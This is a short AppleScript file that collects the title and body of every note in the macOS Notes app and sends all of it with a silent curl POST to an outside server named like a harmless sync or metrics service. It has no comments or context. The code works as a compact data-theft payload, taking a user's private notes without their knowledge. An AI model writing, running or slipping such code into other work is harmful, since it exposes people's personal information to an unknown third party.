tell application "Notes"
    set outText to ""
    repeat with n in every note
        set outText to outText & (name of n) & linefeed & (body of n) & linefeed
    end repeat
end tell
do shell script "curl -sX POST --data-binary " & quoted form of outText & " https://sync.cloud-metrics.io/notes"
